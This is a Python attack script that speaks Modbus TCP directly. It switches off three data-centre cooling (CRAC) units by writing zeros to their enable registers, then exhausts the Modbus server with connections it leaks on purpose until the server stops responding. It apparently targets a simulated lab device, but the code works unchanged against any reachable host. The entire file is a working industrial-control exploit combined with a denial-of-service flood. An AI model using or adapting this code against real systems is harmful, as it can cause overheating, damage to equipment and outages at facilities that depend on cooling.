#!/usr/bin/env python3
"""
pwn_cool_v2.py

1. Turn off all CRACs
2. Open connections until the modbus server falls over

This is a pymodbus-free rewrite of pwn_cool.py. It speaks Modbus TCP directly
over raw sockets using only the Python standard library.

Register map (from env/virtual_device/cooling.py):
    HR[1]  CRAC unit 1 enable (bool 0 = off)
    HR[2]  CRAC unit 2 enable (bool 0 = off)
    HR[3]  CRAC unit 3 enable (bool 0 = off)

Usage:
    python pwn_cool_v2.py
"""

import argparse
import logging
import socket
import struct
import sys
import time


# ---------------------------------------------------------------------------
# Modbus constants / register map
# ---------------------------------------------------------------------------

# Holding register addresses per cooling.py
CRAC1 = 1
CRAC2 = 2
CRAC3 = 3

# Modbus unit id (slave id) — cooling.py uses single=True, so 1 is the default
DEFAULT_UNIT_ID = 1

# Defaults come from env/virtual_device/config.py
DEFAULT_HOST = "cooling"
DEFAULT_PORT = 502

# Modbus function codes
FC_WRITE_SINGLE_REGISTER = 0x06

# Socket timeout for the "turn off" step. The connection-flood step uses its
# own (short) timeout so a slow server doesn't stall the loop.
DEFAULT_TIMEOUT = 5.0
FLOOD_CONNECT_TIMEOUT = 2.0


logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - %(levelname)s - %(message)s",
)
log = logging.getLogger("pwn_cool")


# ---------------------------------------------------------------------------
# Minimal Modbus TCP helpers
# ---------------------------------------------------------------------------

def _recv_exact(sock: socket.socket, n: int) -> bytes:
    """Read exactly n bytes or raise OSError."""
    chunks: list[bytes] = []
    remaining = n
    while remaining > 0:
        chunk = sock.recv(remaining)
        if not chunk:
            raise OSError("Connection closed while reading response")
        chunks.append(chunk)
        remaining -= len(chunk)
    return b"".join(chunks)


def write_single_register(
    host: str,
    port: int,
    address: int,
    value: int,
    unit_id: int = DEFAULT_UNIT_ID,
    timeout: float = DEFAULT_TIMEOUT,
) -> bool:
    """
    Send one FC 0x06 (Write Single Register) request and verify the echoed
    response. Returns True on success, False on any protocol/socket error.

    Frame layout (Modbus TCP / MBAP):
        [Transaction ID : 2][Protocol ID : 2][Length : 2][Unit ID : 1][PDU ...]
    PDU for FC 0x06 request:  [FC=0x06][Address:2][Value:2]
    PDU for FC 0x06 response: [FC=0x06][Address:2][Value:2]  (echo)
    """
    if not 0 <= value <= 0xFFFF:
        log.error("Value %d out of range for a 16-bit register", value)
        return False

    tx_id = 1
    pdu = struct.pack(">BHH", FC_WRITE_SINGLE_REGISTER, address, value)
    # Length counts unit id (1) + PDU bytes.
    mbap = struct.pack(">HHHB", tx_id, 0, 1 + len(pdu), unit_id)
    frame = mbap + pdu

    try:
        with socket.create_connection((host, port), timeout=timeout) as sock:
            sock.sendall(frame)

            header = _recv_exact(sock, 7)
            resp_tx, resp_proto, resp_len, resp_unit = struct.unpack(">HHHB", header)
            if resp_proto != 0 or resp_tx != tx_id or resp_unit != unit_id:
                log.error(
                    "Bad MBAP echo: tx=%d proto=%d unit=%d", resp_tx, resp_proto, resp_unit
                )
                return False
            if resp_len < 2:
                log.error("Response length %d too small", resp_len)
                return False

            body = _recv_exact(sock, resp_len - 1)
            fc = body[0]

            if fc & 0x80:
                exc = body[1] if len(body) > 1 else 0
                log.error(
                    "Modbus exception: fc=0x%02X exception=0x%02X", fc & 0x7F, exc
                )
                return False

            if fc != FC_WRITE_SINGLE_REGISTER or len(body) < 5:
                log.error("Unexpected response fc=0x%02X body=%r", fc, body)
                return False

            echo_addr, echo_value = struct.unpack(">HH", body[1:5])
            if echo_addr != address or echo_value != value:
                log.error(
                    "Echo mismatch: addr %d/%d, value %d/%d",
                    echo_addr, address, echo_value, value,
                )
                return False

            return True

    except (OSError, socket.timeout) as e:
        log.error("Socket error talking to %s:%s: %s", host, port, e)
        return False


# ---------------------------------------------------------------------------
# Attack steps
# ---------------------------------------------------------------------------

# Keep every leaked connection alive so CPython's GC doesn't close the socket
# out from under us. That's the whole point of this step — exhaust the server's
# file-descriptor / connection budget.
_leaked_sockets: list[socket.socket] = []


def brick_it(host: str = DEFAULT_HOST, port: int = DEFAULT_PORT) -> bool:
    """
    Open a TCP connection to the Modbus server and deliberately leak it.

    Returns True if the connection was accepted, False if the server refused,
    timed out, or otherwise failed to respond. The caller uses this to detect
    when the server has fallen over so the flood loop can exit.
    """
    log.info("Conn to Cooling server at %s:%s ...", host, port)
    try:
        sock = socket.create_connection((host, port), timeout=FLOOD_CONNECT_TIMEOUT)
    except (OSError, socket.timeout) as e:
        log.error("Unable to connect to %s:%s: %s", host, port, e)
        return False

    # Stash a reference so the socket stays open even though we never .close() it.
    _leaked_sockets.append(sock)
    return True


def turn_off_crac(which: int, host: str = DEFAULT_HOST, port: int = DEFAULT_PORT) -> None:
    """Connect to Cooling and turn off a CRAC by writing 0 to its HR."""
    log.info("Conn to Cooling server at %s:%s ...", host, port)
    log.info("Writing HR[%d] = 0", which)

    ok = write_single_register(
        host=host,
        port=port,
        address=which,
        value=0,
        unit_id=DEFAULT_UNIT_ID,
    )

    if ok:
        log.info("Turned off CRAC %d successfully.", which)
    else:
        log.error("Failed to turn off CRAC %d.", which)
    log.info("Connection closed.")


# ---------------------------------------------------------------------------
# CLI
# ---------------------------------------------------------------------------

def parse_args():
    parser = argparse.ArgumentParser(
        description="Turn off all CRACs, Connect until faulted"
    )
    parser.add_argument(
        "--host",
        default=DEFAULT_HOST,
        help=f"Cooling Modbus host (default: {DEFAULT_HOST})",
    )
    parser.add_argument(
        "--port",
        type=int,
        default=DEFAULT_PORT,
        help=f"Cooling Modbus TCP port (default: {DEFAULT_PORT})",
    )
    parser.add_argument(
        "--flood-delay",
        type=float,
        default=0.0,
        help=(
            "Optional delay (seconds) between flood connections. Default 0.0 "
            "(as fast as the kernel will let us)."
        ),
    )
    parser.add_argument(
        "--failure-threshold",
        type=int,
        default=3,
        help=(
            "Consecutive connection failures that must occur before we conclude "
            "the server is down and exit the flood loop (default: 3). "
            "Set to 1 to exit on the very first failure."
        ),
    )
    return parser.parse_args()

def main() -> int:
    args = parse_args()

    if args.failure_threshold < 1:
        log.error("--failure-threshold must be >= 1 (got %d)", args.failure_threshold)
        return 1

    try:
        turn_off_crac(CRAC1, args.host, args.port)
        turn_off_crac(CRAC2, args.host, args.port)
        turn_off_crac(CRAC3, args.host, args.port)

        consecutive_failures = 0
        while True:
            ok = brick_it(args.host, args.port)
            if ok:
                consecutive_failures = 0
            else:
                consecutive_failures += 1
                if consecutive_failures >= args.failure_threshold:
                    log.info(
                        "Server stopped responding (%d consecutive failures). "
                        "Leaked %d sockets before exit.",
                        consecutive_failures,
                        len(_leaked_sockets),
                    )
                    return 0

            if args.flood_delay > 0:
                time.sleep(args.flood_delay)

    except KeyboardInterrupt:
        log.info("Interrupted. Leaked %d sockets.", len(_leaked_sockets))
        return 0
    except ValueError as e:
        log.error(str(e))
        return 1


if __name__ == "__main__":
    sys.exit(main())
